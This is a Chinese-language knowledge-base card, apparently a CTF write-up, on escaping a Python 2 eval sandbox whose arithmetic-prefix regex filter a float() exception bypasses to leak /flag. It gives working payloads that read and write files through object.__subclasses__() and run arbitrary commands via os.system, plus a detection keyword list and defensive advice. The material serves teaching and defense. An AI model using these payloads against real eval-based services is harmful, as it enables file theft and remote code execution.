---
id: ctf-web-python-regex-prefix-float-str-exception-flag-echo
title: Python 表达式求值沙箱逃逸：过滤只校验四则运算前缀且 int/float/abs 可收字符串，用 1+2+float(str([].__class__.__mro__[-1].__subclasses__()[40]("/flag").read())) 触发 float 转换异常，从 could not convert string to float 回显 flag
type: scenario
domain: ctf
path: ctf/web
technique: python-regex-prefix-float-exception-subclasses-flag
tags:
- ctf
- web
- python
- sandbox-escape
- eval
- subclasses
- file-read
- exception-leak
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: V1440
  verified_at: '2026-12-20T21:29:19+08:00'
  notes: 主会话按 V1440 删卡说明以不含题名 calc 的新 id 重建；正文与原文 2294 的 Calc 题核对一致（正则前缀绕过 + float 异常回显读 /flag）
url: /docs/ctf/web/ctf-web-python-regex-prefix-float-str-exception-flag-echo/
draft: false
kb_aliases:
- Python 表达式求值沙箱逃逸
- 只允许四则运算绕过
- 四则运算正则前缀
- __subclasses__()[40] file 读文件
- float(str(...)) 异常回显
- Tornado 报错定位 Python 沙箱
---

## 一句话结论

一个只「允许四则运算」的 Python 在线表达式求值服务：过滤用的是 `[0-9.]+\s*[+\-*/]\s*[0-9.]+` 这类只匹配算术前缀的正则，且后端实际对表达式做 Python 求值、`int/float/abs` 等数学函数可带字符串参数；提交 `1+2+float(str([].__class__.__mro__[-1].__subclasses__()[40]('/flag').read()))`，前段 `1+2` 满足正则，后段用 `object.__subclasses__()[40]`（Python 2 的 `file` 类）读 `/flag`，`float()` 抛出的 `ValueError: could not convert string to float: <文件内容>` 被页面当错误信息回显，直接带出 flag。

## 原理

- **识别 Python 沙箱**：访问不存在的路径（如 `robots.txt`）返回 Tornado 的 traceback（`.../tornado/web.py ... raise HTTPError(self._status_code) HTTPError: HTTP 404: Not Found`），据此推断后端是 Python（Tornado），再结合「表达式求值」功能确定是求值沙箱。
- **过滤的弱点**：页面提示只允许四则运算（`[0-9.]+\s*[+\-*/]\s*[0-9.]+`）。作者测试 `1+2+float(1.1)`、`1+2+int('3.3')`、`1+2+abs(3.3)` 均可执行——说明（1）校验只命中/校验表达式开头的四则运算部分（`1+2` 通过），或对函数名等未拦截；（2）后端确实做了 Python 求值（eval）；（3）数学函数允许字符串参数。
- **子类链取 file**：Python 2 中 `[].__class__.__mro__[-1]` 是 `object`，`object.__subclasses__()` 枚举已加载子类，其中 `file` 类可以直接 `file('/flag').read()`（原文演示：先在本地 `>>> [].__class__.__mro__[-1].__subclasses__()` 打印列表找到 `file` 的索引 40；找不到就暴力遍历）。
- **异常回显**：`str(文件内容)` 传给 `float(...)` 必然失败，异常消息 `could not convert string to float: <文件内容>` 被页面原样显示（原文响应：`计算失败。 system failurecould not convert string to float: <文件内容>`）——用报错信息当回显通道。

## 触发条件

- Python 2 的 Web 表达式求值服务对用户表达式做 `eval`；
- 过滤只校验「算术前缀」或只做黑名单，未禁止函数调用/属性访问；
- `file` 等子类在 `object.__subclasses__()` 列表中（或可用其它链读文件）；
- 求值异常信息回显给用户。

## 利用步骤

1. 触发 404 看 traceback（Tornado/Python），确认是 Python 表达式沙箱。
2. 探测可用函数：提交 `1+2+float(1.1)`、`1+2+int('3.3')`、`1+2+abs(3.3)`，确认 `1+2` 前缀过检且数学函数能接收字符串。
3. 枚举子类找 `file` 类索引：本地 `[].__class__.__mro__[-1].__subclasses__()`（原文索引 40 为 file；题目环境不同则遍历 0..n）。
4. 提交 `1+2+float(str([].__class__.__mro__[-1].__subclasses__()[40]('/flag').read()))`。
5. 从「计算失败」异常消息里读出 flag。

## PoC

```text
payload： 1+2+float(str([].__class__.__mro__[-1].__subclasses__()[40]('/flag').read()))
```

原文响应（异常回显）：

```text
计算失败。  system failurecould not convert string to float: <文件内容>
```

原文同时给出的同链常用 payload（`().__class__.__bases__[0]` 等价于 `().__class__.__mro__[-1]`）：

```python
# 读文件
().__class__.__bases__[0].__subclasses__()[40](r'C:\1.php').read()
# 写文件
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')
# 执行任意命令
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]['eval']('__import__("os").system("id")')
```

（上述命令执行 payload 的 `os` 方法名原文写作被截断的 `__import__("os").p`；此处按同一链补全为 `system("id")`，仅作示意。）

## 变体与关联

- 变体：无 `file` 类时改用 `''.__class__.__mro__[1].__subclasses__()` 中其它可读文件/执行命令的类（如 `warnings.catch_warnings` 取 `__globals__`、`subprocess.Popen`、`site._Printer` 等）。
- 变体：回显通道从异常信息换成把文件内容拼进表达式（如 `1+2+len(str(...))` 做位数 oracle）。
- 关联：[[ctf-web-python-eval-chr-concat-time-blind-whitelist]]（表达式白名单下用 chr 拼接 + 时间盲注的同类沙箱题）。

## 检测与防御

- **检测**：4xx 错误页泄露 Tornado/Python traceback；表达式输入中出现 `__class__`、`__subclasses__`、`__mro__`、`__globals__`、`open(`、`file(`、`import` 等；报错信息包含 `could not convert string to float` 之外的异常堆栈。
- **防御**：不要 `eval` 用户输入，改用 AST 白名单（`ast.parse` + 只放行数字/四则运算节点）；正则用 `fullmatch` 并锚定整串；禁止属性访问与函数调用；错误信息统一为通用文案，不回显异常细节。
